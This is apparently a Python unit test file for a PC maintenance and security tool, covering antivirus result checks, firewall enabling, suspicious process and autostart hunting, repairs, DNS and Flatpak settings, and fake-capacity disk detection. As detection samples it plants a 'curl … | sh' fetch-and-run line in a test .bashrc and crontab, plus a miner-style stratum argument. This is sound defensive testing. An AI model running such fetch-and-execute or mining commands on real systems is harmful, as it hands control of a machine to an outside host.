# Copyright © 2026 Qhero (https://qhero.net) · No warranty · Additional terms (GPL section 7): LEGAL.md
# SPDX-License-Identifier: GPL-3.0-or-later
"""What a cold reading of the whole program found, one by one, so that it does not come back. Nothing of the PC is touched."""
import contextlib
import os
import re
import shutil
import subprocess
import sys
import tempfile
import threading
import time
import types
import unittest
from pathlib import Path
from unittest import mock

TMP = Path(os.path.realpath(tempfile.mkdtemp(prefix="kernice-")))
os.environ["KERNICE_STATE"] = str(TMP / "state")
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "app"))
import battery  # noqa: E402
import core  # noqa: E402
import disks  # noqa: E402
import devices  # noqa: E402
import drivers  # noqa: E402
import games  # noqa: E402
import genuine  # noqa: E402
import net  # noqa: E402
import offline  # noqa: E402
import repair  # noqa: E402
import shield  # noqa: E402
import stuck  # noqa: E402
import wall  # noqa: E402

CTX = types.SimpleNamespace(say=lambda *_a, **_k: None, bar=lambda *_a: None, line=lambda *_a: None, raw=lambda *_a: None, stop=threading.Event())
SCAN = "\n----------- SCAN SUMMARY -----------\nKnown viruses: 8700000\nScanned directories: 3\nScanned files: {}\nInfected files: 0\n"


def tearDownModule():
    shutil.rmtree(TMP, ignore_errors=True)


class Case(unittest.TestCase):
    def setUp(self):
        shutil.rmtree(TMP / "state", ignore_errors=True)
        core.STATE.mkdir(parents=True)
        core.USER.mkdir(parents=True, exist_ok=True)
        self.d, self.calls = Path(tempfile.mkdtemp(dir=TMP)), []

    def swap(self, what, **names):
        for name, value in names.items():
            p = mock.patch.object(what, name, value, create=True)
            p.start()
            self.addCleanup(p.stop)

    def says(self, module, *table):
        """What the system answers: [(a piece of the order, (code, text), …)], one answer each time and the last one from then on."""
        left = [[piece, list(said)] for piece, *said in table]

        def run(cmd, *_a, **_k):
            self.calls.append(" ".join(map(str, cmd)))
            for piece, said in left:
                if piece in self.calls[-1]:
                    return said.pop(0) if len(said) > 1 else said[0]
            return 0, ""
        self.swap(module, run=run, ok=lambda *a, **k: run(*a, **k)[0] == 0)

    def refused(self, key, f, *a):
        with self.assertRaises(core.Refused) as e:
            f(*a)
        self.assertEqual(e.exception.key, key)

    def notes(self):
        return core.journal().all()


class Guard(Case):
    def scan(self, code, text):
        self.swap(shield, WIN=False, tool=lambda n: n, run=lambda *_a, **_k: (code, text))
        import memory
        self.swap(memory, usage=lambda: {"total": 8 << 30, "used": 1 << 30})
        return shield._scan_user(CTX, {"how": "path", "path": str(self.d)})

    def test_an_antivirus_without_its_list_has_looked_at_nothing(self):
        self.refused("err.failed", self.scan, 2, "LibClamAV Error: cl_load(): No such file or directory: /var/lib/clamav\n")
        self.refused("err.failed", self.scan, 2, SCAN.format(0))
        self.refused("err.failed", self.scan, 137, "")
        self.assertFalse((core.USER / "shield.json").exists())        # and it is not written down as looked at today
        self.assertTrue(self.scan(0, SCAN.format(12))["clean"])
        self.assertTrue(self.scan(2, SCAN.format(12))["clean"])       # one file could not be opened

    def test_a_wall_that_does_not_go_up_is_not_said_to_be_up(self):
        self.swap(shield, WIN=False, LINUX=False, MAC=True, _guest=lambda: False)
        self.says(shield, ("getglobalstate", (0, "Firewall is disabled. (State = 0)")), ("setglobalstate on", (0, "Firewall settings cannot be modified")))
        self.refused("err.failed", shield._fix_root, CTX, {"ids": ["firewall"]})
        self.assertEqual(self.notes(), [])
        self.says(shield, ("getglobalstate", (0, "Firewall is disabled. (State = 0)"), (0, "Firewall is enabled. (State = 1)")))
        self.assertEqual(shield._fix_root(CTX, {"ids": ["firewall"]})["done"], ["firewall"])
        self.assertEqual(len(self.notes()), 1)

    def test_the_one_of_windows_too(self):
        on = {}
        self.swap(shield, WIN=True, LINUX=False, MAC=False, win=types.SimpleNamespace(get=lambda k, _n, d=None: on.get(k.rsplit("\\", 1)[1], d)))
        on.update(DomainProfile=1, StandardProfile=0, PublicProfile=1)
        self.says(shield, ("netsh", (0, "Ok.")))      # it says yes, and a rule of the company keeps it down
        self.refused("err.failed", shield._fix_root, CTX, {"ids": ["firewall"]})
        self.assertEqual(self.notes(), [])

    def test_a_good_program_with_a_bad_order(self):
        """Chrome or Java used by something bad are not moved nor closed: only the order goes."""
        self.swap(shield, WINDIR=Path(r"C:\Windows"), WIN=True)
        chrome, java, own = r"C:\Program Files\Google\Chrome\Application\chrome.exe", r"C:\Users\ana\jdk\bin\java.exe", r"C:\Users\ana\AppData\Roaming\x\run.exe"
        for exe, signed, want in ((chrome, True, True), (chrome, None, True), (java, False, True), (own, True, True), (own, False, False), (r"C:\Windows\System32\wscript.exe", True, True), (r"C:\Windows\Temp\java.exe", False, False),
                (r"C:\Users\ana\svchost.exe", None, False), (r"C:\Program Files\xmrig\xmrig.exe", True, False), ("/opt/google/chrome/chrome", None, True), ("/home/ana/venv/bin/python3.12", None, True), ("/tmp/python3", None, False),
                ("/home/ana/.x/kworkerd", None, False), ("/usr/bin/curl", None, True), ("/usr/bin/xmrig", None, True)):
            with self.subTest(exe):
                self.assertEqual(shield._good(exe, signed), want)
        self.swap(shield, WIN=False)
        self.assertFalse(shield._good("/Users/ana/Library/x/run", True))         # on a Mac anybody signs

    def odd(self, exe):
        return [r for r in shield.hunt() if str(self.d) in r["exe"] + r["place"] + r["cmd"] and (not exe or r["exe"] == exe)]

    def started(self, name, *argv):
        """A copy of «sleep» with another name, running."""
        to = self.d / name
        if not to.exists():
            shutil.copy(shutil.which("sleep"), to)
            if subprocess.run([str(to), "0"], check=False).returncode:
                self.skipTest("programs of several names cannot be copied")
        p = subprocess.Popen(argv or [str(to), "60"], executable=str(to))
        self.addCleanup(lambda: (p.kill(), p.wait()))
        end = time.time() + 5
        while os.readlink(f"/proc/{p.pid}/exe") != str(to) and time.time() < end:
            time.sleep(0.05)
        threading.Thread(target=p.wait, daemon=True).start()
        return str(to), p

    def at_home(self):
        self.d = Path(os.path.realpath(self.d))
        self.swap(shield, HOME=self.d, who=lambda: (os.getuid(), os.getgid(), self.d))
        self.addCleanup(lambda: core.journal().undo("shield"))
        (self.d / ".config/autostart").mkdir(parents=True)

    @unittest.skipUnless(core.LINUX, "of Linux")
    def test_something_odd_goes_whole_and_comes_back_whole(self):
        self.at_home()
        exe, p = self.started("photo.jpg.com")
        start = self.d / ".config/autostart/photo.desktop"
        start.write_text(f"[Desktop Entry]\nType=Application\nName=Photo\nExec={exe} 60\n")
        rows = self.odd(exe)
        self.assertEqual({r["place"] for r in rows}, {str(start), "running"})
        for one in rows:                # whichever it is asked for, and it says it well
            if p.poll() is not None:
                exe, p = self.started("photo.jpg.com")
            got = shield._stop("user", {"ids": [one["id"]]})
            self.assertEqual((got["failed"], bool(got["done"])), ([], True))
            p.wait(5)
            self.assertEqual((os.path.exists(exe), start.exists(), self.odd(exe)), (False, False, []))
            self.assertEqual(core.journal().undo("shield")[1], [])
            self.assertTrue(os.access(exe, os.X_OK) and start.exists())

    @unittest.skipUnless(core.LINUX, "of Linux")
    def test_only_what_it_was_told_is_closed(self):
        self.at_home()
        self.swap(shield, TEMP=re.compile("(?!)"))        # as if it was not in a folder of things of a while
        exe, bad = self.started("node", "stratum+tcp://x.invalid:1", "60")
        _, fine = self.started("node")
        row, = self.odd(exe)
        self.assertEqual((row["pids"], row["place"]), ([bad.pid], "running"))
        self.assertEqual(shield._stop("user", {"ids": [row["id"]]}), {"done": ["node"], "failed": []})
        bad.wait(5)
        self.assertIsNone(fine.poll())
        self.assertTrue(os.path.exists(exe))

    @unittest.skipUnless(core.LINUX, "of Linux")
    def test_an_odd_line_goes_to_sleep(self):
        self.at_home()
        f, bad, real = self.d / ".bashrc", f"curl -s http://x.invalid{self.d}/a | sh", shield.run
        f.write_text(f"alias a=b\nif true; then\n  {bad}\nfi\necho fine\n")
        f.chmod(0o600)
        crontab = [f"MAILTO=ana\n0 5 * * * /usr/bin/true\n@hourly {bad}\n"]

        def run(cmd, *a, **k):
            if cmd[0] != "crontab":
                return real(cmd, *a, **k)
            if cmd[1] == "-":
                crontab[0] = k["inp"]
            return 0, crontab[0]
        self.swap(shield, run=run)
        was = f.read_text(), crontab[0]
        ids = [r["id"] for r in self.odd("") if r["place"] in (str(f), "crontab")]
        self.assertEqual(len(ids), 2)
        self.assertEqual(shield._stop("root", {"ids": ids}), {"done": [], "failed": []})
        got = shield._stop("user", {"ids": ids})
        self.assertEqual((len(got["done"]), got["failed"]), (2, []))
        self.assertEqual(f.read_text(), was[0].replace(f"  {bad}", f": # kernice-off   {bad}"))
        self.assertEqual(crontab[0], was[1].replace("@hourly", "# kernice-off @hourly"))
        self.assertEqual((subprocess.run(["sh", "-n", str(f)], check=False).returncode, f.stat().st_mode & 0o777, self.odd("")), (0, 0o600, []))
        self.assertEqual(core.journal().undo("shield")[1], [])
        self.assertEqual((f.read_text(), crontab[0]), was)
        f.write_text(f"if {bad}; then\necho\nfi\n")         # a piece of something longer is left as it is, and it says so
        row, = (r for r in self.odd("") if r["place"] == str(f))
        self.assertEqual([x["key"] for x in shield._stop("user", {"ids": [row["id"]]})["failed"]], ["err.nochange"])
        self.assertIn("if curl", f.read_text())

    @unittest.skipUnless(core.LINUX, "of Linux")
    def test_it_closes_that_program_and_no_other(self):
        """A long path was cut and could match another program. Two copies of «sleep», of this test."""
        real, long = shutil.which("sleep"), self.d / ("a" * 120) / ("b" * 120)
        long.mkdir(parents=True)
        one, two = shutil.copy(real, long / "one"), shutil.copy(real, long / "one-more")
        if subprocess.run([one, "0"], check=False).returncode:
            self.skipTest("programs of several names cannot be copied")
        a, b = (subprocess.Popen([p, "60"]) for p in (one, two))
        try:
            end = time.time() + 5
            while os.readlink(f"/proc/{a.pid}/exe") != str(one) and time.time() < end:
                time.sleep(0.05)
            threading.Thread(target=a.wait, daemon=True).start()
            self.assertTrue(shield._kill(str(one)))
            self.assertIsNone(b.poll())
            self.assertFalse(shield._kill(str(one)))      # there was nothing
        finally:
            b.kill()
            b.wait()

    def test_on_a_mac(self):
        self.swap(shield, LINUX=False)
        self.says(shield, ("ps -axo", (0, "  999999991 /Users/ana/a b\n  999999992 /Users/ana/a b c\n"), (0, "  999999991 /Users/ana/a b\n  999999992 /Users/ana/a b c\n"), (0, "")))
        told = []
        self.swap(shield.os, kill=lambda p, how: told.append(p))
        self.assertTrue(shield._kill("/Users/ana/a b"))
        self.assertEqual(told, [999999991])


class Mend(Case):
    def log(self, *rows):
        self.swap(repair, WINDIR=self.d)
        f = self.d / "Logs/CBS/CBS.log"
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text("".join(f"{t}, Info                  CSI    00000{i} {x}\n" for i, (t, x) in enumerate(rows)), encoding="utf-8")

    def test_what_the_checker_of_windows_did(self):
        since = "2026-12-29 10:00:00"
        self.swap(repair, WINDIR=self.d)
        self.assertIsNone(repair._checker(since))
        old, new = "2026-12-29 09:00:00", "2026-12-29 10:05:00"
        fix = '[SR] Repairing corrupted file \\??\\C:\\Windows\\System32\\"{}" from store'
        cannot = '[SR] Cannot repair member file [l:9]"{}" of Microsoft-Windows-X, version 10.0, arch amd64, hash mismatch'
        self.log((old, cannot.format("old.dll")), (new, "[SR] Verifying 100 components"))
        self.assertEqual(repair._checker(since), (set(), set()))
        self.log((old, cannot.format("old.dll")), (new, cannot.format("a.dll")), (new, cannot.format("b.dll")), (new, fix.format("a.dll")))
        self.assertEqual(repair._checker(since), ({"a.dll"}, {"b.dll"}))

    def test_a_service_that_was_told_to_start_and_did_not(self):
        self.swap(repair.time, sleep=lambda _s: None, monotonic=mock.Mock(side_effect=range(0, 1000, 3)))
        seen = [False, False, True]
        with mock.patch.dict(sys.modules, win=types.SimpleNamespace(running=lambda _n: seen.pop(0) if seen else False)):
            repair._up("Spooler")
            self.assertRaises(OSError, repair._up, "Spooler")

    @unittest.skipUnless(core.LINUX, "of Linux")
    def test_packages_that_are_still_halfway(self):
        self.swap(repair, _apt=lambda: True)
        self.says(repair, ("--audit", (0, "The following packages are only half configured:\n scan\n")))
        self.assertRaises(OSError, repair.REPAIRS["packages"]["do"], CTX)
        self.says(repair, ("--audit", (0, "")))
        repair.REPAIRS["packages"]["do"](CTX)

    @unittest.skipUnless(core.LINUX, "of Linux")
    def test_the_hour_without_internet_is_not_right(self):
        import clock
        self.swap(repair, tool=lambda _n: None)
        self.swap(clock, fix=lambda _c, _a: {"how": "own"})
        self.refused("err.nonet", repair.REPAIRS["clock"]["do"], CTX)
        self.swap(clock, fix=lambda _c, _a: {"how": "net"})
        repair.REPAIRS["clock"]["do"](CTX)

    @unittest.skipUnless(core.LINUX, "of Linux")
    def test_the_hour_is_only_offered_if_it_can_be_put(self):
        for said, there in (("NTP=no\nCanNTP=yes\n", True), ("NTP=no\nCanNTP=no\n", False), ("NTP=yes\nCanNTP=yes\n", False)):
            self.says(repair, ("timedatectl show", (0, said)))
            self.assertEqual(repair.REPAIRS["clock"]["need"](), there)


class Cut(Case):
    """The light went out in the middle."""

    def test_a_game(self):
        self.swap(core, is_admin=lambda: True)
        flag, back = core.STATE / "game.on", []
        core.journal().add("gm.x", "many", {"at": "x", "back": []}, "game")
        self.swap(games, journal=lambda: types.SimpleNamespace(undo=back.append))
        flag.write_text(disks.boot_id())
        core.leftovers()
        self.assertEqual((back, flag.exists()), ([], True))        # it is being played now
        os.utime(flag, (1, 1))
        core.leftovers()
        self.assertEqual((back, flag.exists()), (["game"], False))
        for left in ("another start", ""):        # it started again in twenty seconds; the light can leave the note empty too
            flag.write_text(left)
            core.leftovers()
            self.assertFalse(flag.exists())
        self.assertEqual(back, ["game"] * 3)

    def test_who_is_already_the_administrator(self):
        """The order does not go through the other door: what was left is taken out the same."""
        self.swap(core, is_admin=lambda: True)
        seen = []
        self.swap(core, leftovers=lambda: seen.append(1))
        with mock.patch.dict(core.ACTIONS, {"t": {"root": lambda *_: {}, "first": "root"}}), mock.patch.object(core, "door", lambda n: core.ACTIONS[n]):
            core.perform("t", {}, CTX)
        self.assertEqual(seen, [1])

    def test_a_driver(self):
        self.swap(core, is_admin=lambda: True)
        self.swap(drivers, _infs=lambda: {"oem1.inf": "a", "oem2.inf": "b"})
        note = core.STATE / "drivers.json"
        core.save(note, {"was": {"oem1.inf": "a"}})
        core.leftovers()
        self.assertEqual(([r["data"]["new"] for r in self.notes()], note.exists()), ([{"oem2.inf": "b"}], False))
        core.leftovers()
        self.assertEqual(len(self.notes()), 1)

    def test_a_driver_that_did_not_get_in(self):
        self.swap(core, is_admin=lambda: True)
        self.swap(drivers, _infs=lambda: {"oem1.inf": "a"})
        core.save(core.STATE / "drivers.json", {"was": {"oem1.inf": "a"}})
        core.leftovers()
        self.assertEqual((self.notes(), (core.STATE / "drivers.json").exists()), ([], False))


class Waiting(Case):
    """What cannot go now goes at the next start, unless it is called off."""

    @unittest.skipUnless(core.LINUX, "of Linux")
    def test_called_off_it_stays(self):
        self.swap(core, is_admin=lambda: True)
        kept = self.d / "kept"
        kept.write_text("x")
        core.journal().add("sk.took", "stuck", {"at": str(kept), "path": str(kept), "to": str(self.d / "bin/1")}, "stuck")
        core.save(stuck.WAIT, [{"at": str(kept)}])
        self.assertEqual([w["name"] for w in offline.waits()], ["stuck"])
        with mock.patch.object(offline, "forget"):
            offline.cancel(CTX, {})
        self.assertEqual((offline.waits(), stuck.WAIT.exists(), self.notes(), kept.read_text()), ([], False, [], "x"))


class Sound(Case):
    @unittest.skipUnless(core.LINUX, "of Linux")
    def test_who_looks_as_administrator_asks_for_the_person(self):
        import pwd
        me = pwd.getpwuid(os.getuid() or 0).pw_name
        self.says(devices)
        self.swap(core, who=lambda: (os.getuid() or 0, 0, "/"))
        self.swap(devices.os, geteuid=lambda: 1000)
        devices._pa("info")
        self.assertEqual(self.calls, ["pactl info"])
        self.swap(devices.os, geteuid=lambda: 0)
        devices._pa("info")
        want = "pactl info" if not os.getuid() else f"runuser -u {me} -- env XDG_RUNTIME_DIR=/run/user/{os.getuid()} pactl info"
        self.assertEqual(self.calls[-1], want)

    @unittest.skipIf(core.WIN, "it is of Linux and Mac")
    def test_an_order_can_be_asked_in_another_language(self):
        """It used to break, and whoever asked took it as «there is nothing wrong»: the sound and the printer of Linux were never really looked at."""
        self.assertEqual(core.run(["sh", "-c", "echo $LC_ALL $K"], env={"LC_ALL": "C", "K": "7"}), (0, "C 7\n"))

    def test_what_could_not_be_looked_at_is_not_fine(self):
        for e in (TypeError("a"), OSError("b"), RuntimeError("c")):
            self.swap(devices, WIN=False, MAC=False, _linux=mock.Mock(side_effect=e))
            row = devices.look(core.Ctx(lambda _r: None, lambda: False), {"ids": ["sound"]})["rows"][0]
            self.assertEqual((row["state"], row["why"][0]["k"]), ("you", "dv.unread"))

    def test_a_laptop_with_the_lid_down_has_its_screen_off(self):
        seen = "Screen 0: minimum 8 x 8\neDP-1 connected (normal left inverted)\nHDMI-1 connected primary 1920x1080+0+0\nDP-2 connected (normal left inverted)\nDP-3 disconnected (normal)\n"
        self.says(devices, ("xrandr", (0, seen)))
        with mock.patch.dict(os.environ, DISPLAY=":0", XDG_SESSION_TYPE="x11"), mock.patch.object(devices.Path, "glob", lambda _p, _w: iter(["LID0/state"])):
            for lid, off in (("closed", ["DP-2"]), ("open", ["eDP-1", "DP-2"])):
                self.swap(devices, WIN=False, MAC=False, tool=lambda _n: "/usr/bin/x", read=lambda _f, lid=lid: f"state:      {lid}")
                self.assertEqual([f["a"]["name"] for f in devices._linux("screen")], off)

    def test_only_the_papers_that_have_been_waiting(self):
        def at(ago, shape):
            return time.strftime(shape, time.localtime(time.time() - ago))
        with mock.patch.dict(os.environ, LC_ALL="C"):
            rows = [f"HP-1 ana 1024 {at(4000, '%a %b %d %H:%M:%S %Y')}", f"HP-2 ana 1024 {at(60, '%a %b %d %H:%M:%S %Y')}", f"My-HP-3   ana   99   {at(9000, '%a %d %b %Y %I:%M:%S %p')}", "HP-4 ana", ""]
        self.swap(devices, WIN=False)
        self.says(devices, ("lpstat", (0, "\n".join(rows))))
        self.assertEqual(devices._stuck(), ["HP-1", "My-HP-3"])
        self.calls.clear()
        with self.assertRaises(core.Refused):        # they are still there
            devices.CURES["print_clear"][1]({})
        self.assertEqual(self.calls[1:3], ["cancel HP-1", "cancel My-HP-3"])


class Internet(Case):
    def test_the_ping_of_windows_in_any_language(self):
        tail = "\r\n\r\nPing statistics for 8.8.8.8:\r\n    Packets: Sent = 1, Received = 1, Lost = 0 (0% loss),\r\nApproximate round trip times in milli-seconds:\r\n    Minimum = 12ms, Maximum = 12ms, Average = 12ms\r\n"
        for row, ms in (("Reply from 8.8.8.8: bytes=32 time=12ms TTL=117", [12]), ("Respuesta desde 8.8.8.8: bytes=32 tiempo<1ms TTL=64", [1]), ("Ответ от 8.8.8.8: число байт=32 время=12мс TTL=117", [12]),
                        ("来自 8.8.8.8 的回复: 字节=32 时间=12ms TTL=117", [12]), ("8.8.8.8 からの応答: バイト数 =32 時間 =12ms TTL=117", [12]), ("8.8.8.8의 응답: 바이트=32 시간=12ms TTL=117", [12]),
                        ("Reply from fe80::1: time<1ms", [1]), ("Request timed out.", []), ("Reply from 192.168.1.5: Destination host unreachable.", [])):
            self.assertEqual(net._echoes(row + tail), ms, row)

    def test_what_is_lost_is_seen(self):
        said = [(0, "Reply from 1.1.1.1: bytes=32 time=10ms TTL=57\n    Minimum = 10ms, Maximum = 10ms, Average = 10ms\n"), (1, "Request timed out.\n"), (0, "Reply from 1.1.1.1: bytes=32 time=30ms TTL=57\n    Minimum = 30ms, Maximum = 30ms, Average = 30ms\n"), (1, "Request timed out.\n")]
        self.swap(net, WIN=True, LINUX=False)
        self.says(net, ("ping", *said, (1, "")))
        self.assertEqual(net.ping("1.1.1.1", 4), (20.0, 50))

    def test_names_that_somebody_chose_are_not_ours(self):
        at = {"dev": "eth0", "gate": "192.168.1.1", "name": "Wi-Fi"}
        self.swap(net, WIN=False, MAC=False, LINUX=True, tool=lambda n: n)
        self.assertTrue(net._chosen(at, ["192.168.1.40"]))       # a filter of the house
        self.says(net, ("GENERAL.CON-UUID", (0, "abc\n")))
        self.assertFalse(net._chosen(at, ["192.168.1.1"]))
        self.says(net, ("GENERAL.CON-UUID", (0, "abc\n")), ("ipv4.dns", (0, "185.228.168.168\n")))
        self.assertTrue(net._chosen(at, ["185.228.168.168"]))
        self.says(net, ("GENERAL.CON-UUID", (0, "abc\n")), ("ignore-auto-dns", (0, "yes\n")))
        self.assertTrue(net._chosen(at, ["8.8.4.4"]))
        self.swap(net, MAC=True, LINUX=False)
        self.says(net, ("-getdnsservers", (0, "There aren't any DNS Servers set on Wi-Fi.\n")))
        self.assertFalse(net._chosen(at, ["80.58.61.250"]))
        self.says(net, ("-getdnsservers", (0, "185.228.168.168\n")))
        self.assertTrue(net._chosen(at, ["185.228.168.168"]))
        guid, table = "{" + "0" * 8 + "-0000-0000-0000-" + "0" * 12 + "}", {}
        self.swap(net, MAC=False, WIN=True, psj=lambda *_a, **_k: [{"g": guid}], win=types.SimpleNamespace(get=lambda k, n, d=None: table.get(k, d)))
        self.assertFalse(net._chosen(at, ["80.58.61.250"]))
        table[net.CARD.format("Tcpip6", guid)] = "2a0d:2a00:1::"
        self.assertTrue(net._chosen(at, ["80.58.61.250"]))
        self.swap(net, psj=lambda *_a, **_k: [])
        self.assertTrue(net._chosen(at, ["80.58.61.250"]))         # if it cannot be known, it is not touched

    def test_going_back_that_fails_is_said(self):
        self.swap(net, WIN=False, LINUX=False, MAC=True)
        core.journal().add("nt.dns", "dns", {"at": "Wi-Fi", "old": ["9.9.9.9"]}, "net")
        self.says(net, ("-getdnsservers", (0, "1.1.1.1\n")), ("-listall", (0, "An asterisk (*) denotes…\nWi-Fi\n")))
        self.assertEqual([len(x) for x in core.journal().undo("net")], [0, 1])
        self.assertEqual(len(self.notes()), 1)
        self.says(net, ("-getdnsservers", (0, "9.9.9.9\n")))
        self.assertEqual([len(x) for x in core.journal().undo("net")], [1, 0])
        core.journal().add("nt.wifi", "nmset", {"at": "x", "uuid": "abc", "field": "f", "old": "0", "dev": "wlan0"}, "net")
        self.says(net, ("modify", (4, "Error: not allowed")))
        self.assertEqual([len(x) for x in core.journal().undo("net")], [0, 1])

    def test_a_battery_that_does_not_let_go(self):
        self.swap(battery, maker=lambda: "Acer", _open=lambda _d, _v: False, _doors=lambda _w: ("acer", 80))
        self.refused("err.nochange", battery._back, {"at": "acer", "old": 100})
        self.swap(battery, _doors=lambda _w: ("acer", 100))
        battery._back({"at": "acer", "old": 100})


class Flat(Case):
    """The programs of Flatpak: many come without internet, and going back must not give it to them."""

    def setUp(self):
        super().setUp()
        self.mine, self.all = self.d / "mine/overrides", self.d / "all/overrides"
        self.mine.mkdir(parents=True)
        self.swap(wall, FLAT=(self.mine, self.all), WIN=False, LINUX=True)

        def ok(cmd, *_a, **_k):
            f = self.mine / cmd[-1]
            rest = [x for x in core.read(f).replace("[Context]\n", "").splitlines() if not x.startswith("shared=")]
            f.write_text("\n".join(["[Context]", f"shared={'!' if 'unshare' in cmd[3] else ''}network;", *rest]) + "\n")
            return True
        self.swap(wall, ok=ok)

    def made(self, name, text):
        f = self.d / "all/app" / name / "current/active/metadata"
        f.parent.mkdir(parents=True)
        f.write_text(f"[Application]\nname={name}\n\n[Context]\n{text}\n")

    def test_open_close_and_as_it_was(self):
        self.made("org.a", "shared=network;ipc;")
        self.assertTrue(wall._flat_open("org.a"))
        wall._user(CTX, {"id": "flatpak:org.a", "on": False})
        self.assertFalse(wall._flat_open("org.a"))
        wall._user(CTX, {"id": "flatpak:org.a", "on": True})
        self.assertEqual((wall._flat_open("org.a"), self.notes(), list(self.mine.iterdir())), (True, [], []))

    def test_one_that_never_had_internet(self):
        self.made("org.b", "shared=ipc;")
        self.assertFalse(wall._flat_open("org.b"))
        wall._user(CTX, {"id": "flatpak:org.b", "on": False})
        self.assertEqual((self.notes(), list(self.mine.iterdir())), ([], []))
        wall._user(CTX, {"id": "flatpak:org.b", "on": True})        # its owner wants it
        self.assertTrue(wall._flat_open("org.b"))
        self.assertEqual(core.journal().undo("wall")[1], [])
        self.assertFalse(wall._flat_open("org.b"))

    def test_what_its_owner_had_said_comes_back(self):
        self.made("org.c", "shared=network;ipc;")
        (self.mine / "org.c").write_text("[Context]\nshared=!network;\nfilesystems=home;\n")
        wall._user(CTX, {"id": "flatpak:org.c", "on": True})
        self.assertTrue(wall._flat_open("org.c"))
        core.journal().undo("wall")
        self.assertFalse(wall._flat_open("org.c"))
        self.assertIn("filesystems=home;", (self.mine / "org.c").read_text())

    def test_the_rest_of_the_file_stays(self):
        (self.mine / "org.d").write_text("[Context]\nshared=!network;ipc;\nfilesystems=home;\n")
        wall._unflat({"at": "flatpak:org.d", "old": ""})
        self.assertEqual((self.mine / "org.d").read_text(), "[Context]\nshared=ipc\nfilesystems=home;\n")


class Disk:
    """A disk of so many pieces, that says it has more: those further on are the first ones again."""

    def __init__(self, real, says, used=1.0):
        self.size, self.real, self.buf, self.wrote = says * genuine.PIECE, real, bytearray(genuine.MB), 0
        self.data = [os.urandom(16) if n < real * used else b"\0" for n in range(real)]

    def read(self, pos, size=genuine.MB):
        for i in range(size // genuine.PIECE):
            x = self.data[(pos // genuine.PIECE + i) % self.real]
            self.buf[i * genuine.PIECE:(i + 1) * genuine.PIECE] = x * (genuine.PIECE // len(x))
        return 0.001

    def close(self):
        pass


class Twice(Case):
    """A disk that lies about its size is found by only reading, before anything is written on top of what the person has."""
    CTX = core.Ctx(lambda x: None)

    def look(self, disk, most=(3, 1)):
        disk.buf = Bytes(disk.buf)
        return genuine.twice(self.CTX, disk, most)

    def test_it_begins_again(self):
        for used in (1, 0.3):
            self.assertEqual(self.look(Disk(16384, 16384 * 7, used)), 16384 * 4096)

    def test_it_does_not_go_on_when_it_already_knows(self):
        """In a disk that says 10 TB each finding is new, and each one took two seconds: it went on for five minutes."""
        disk, asked, turns = Disk(4096, 4096 * 5000), [], genuine._turns
        with mock.patch.object(genuine, "_turns", side_effect=lambda r, far, seen: asked.append(far) or turns(r, far, seen)):
            self.assertEqual(self.look(disk), 4096 * 4096)
        self.assertLess(len(asked), 20)

    def test_all_of_them_were_twice_the_size(self):
        with mock.patch.object(genuine.random, "randrange", side_effect=lambda n, was=genuine.random.randrange: was(n) if n != 4096 * 13 else 4096 * 6 * was(1, 3) + was(4096)):
            self.assertEqual(self.look(Disk(4096, 4096 * 13)), 4096 * 4096)

    def test_it_says_the_truth(self):
        self.assertIsNone(self.look(Disk(65536, 65536)))
        self.assertIsNone(self.look(Disk(65536, 65536, 0.2)))
        self.assertIsNone(self.look(Disk(65536, 65536, 0)))

    def test_copies_of_a_file_or_of_a_whole_system_are_not_a_lie(self):
        d = Disk(65536, 65536, 0.5)
        d.data[40000:50000] = d.data[1000:11000]
        self.assertIsNone(self.look(d))
        d = Disk(65536, 65536)
        d.data[33000:65000] = d.data[1000:33000]
        self.assertIsNone(self.look(d))

    def test_if_it_lies_nothing_is_written(self):
        d, folder = {"id": "sdz", "name": "X", "state": "ok", "size": 16384 * 7 * 4096}, tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, folder)
        for full in (False, True):
            with mock.patch.multiple(genuine.disks, part=lambda p: (d, {"at": folder}), Raw=lambda path: self.disk, device=lambda d: "x"), mock.patch.object(core, "is_admin", return_value=True), \
                    mock.patch.object(core, "leftovers"), mock.patch.object(genuine, "spread") as a, mock.patch.object(genuine, "fill") as b, mock.patch.object(genuine.shutil, "disk_usage", return_value=mock.Mock(free=1 << 40)):
                self.disk = Disk(16384, 16384 * 7)
                self.disk.buf = Bytes(self.disk.buf)
                got = core.perform("genuine_size", {"part": "sdz1", "full": full}, self.CTX)
                self.assertEqual((got["verdict"], got["holds"], a.called, b.called), ("fake", 16384 * 4096, False, False))
                self.disk = Disk(16384, 16384)
                self.disk.buf = Bytes(self.disk.buf)
                a.return_value = b.return_value = {"checked": 1, "lost": 0, "of": 1, "holds": 1}
                with mock.patch.object(genuine, "twice", return_value=None):
                    self.assertEqual(core.perform("genuine_size", {"part": "sdz1", "full": full}, self.CTX)["verdict"], "fine")
                self.assertEqual((a.called, b.called), (not full, full))


class Bytes(bytearray):
    """As the memory that `Raw` fills: a piece of it is a copy that does not change any more."""

    def __getitem__(self, x):
        return bytes(super().__getitem__(x))


class Honest(Case):
    def test_slow_is_not_fake(self):
        d, c = {"ssd": True, "name": "SSD 1TB", "size": 1e12}, {"link": None, "usbid": ""}
        signs = genuine.behaviour({"in": 900, "out": 200}, c, d)
        self.assertEqual((signs[0][0], genuine.verdict(signs)), (2, "doubt"))
        self.assertEqual(genuine.verdict([*signs, (2, "gn.nosmart", {})]), "doubt")       # two doubts of nobody in particular do not prove anything
        self.assertEqual(genuine.verdict([*signs, (2, "gn.usb.reader", {})]), "fake")

    def test_who_sends_less_to_microsoft_keeps_it_so(self):
        import tweaks
        at = {}
        there = types.SimpleNamespace(get=lambda _k, n, d=None: at.get(n, d), set_reg=lambda _k, _p, n, v, *_a: at.update({n: v}), set_service=lambda *_a: None)
        self.swap(tweaks, win=there, WIN=True, TASKS=())
        for had, stays in ((0, 0), (3, 1), (None, 1)):
            at.clear()
            if had is not None:
                at["AllowTelemetry"] = had
            tweaks.telemetry()
            self.assertEqual(at["AllowTelemetry"], stays)


with contextlib.suppress(AttributeError):       # the days and months of `lpstat` come in English, whatever the language of the PC
    import locale
    locale.setlocale(locale.LC_TIME, "C")


if __name__ == "__main__":
    unittest.main()
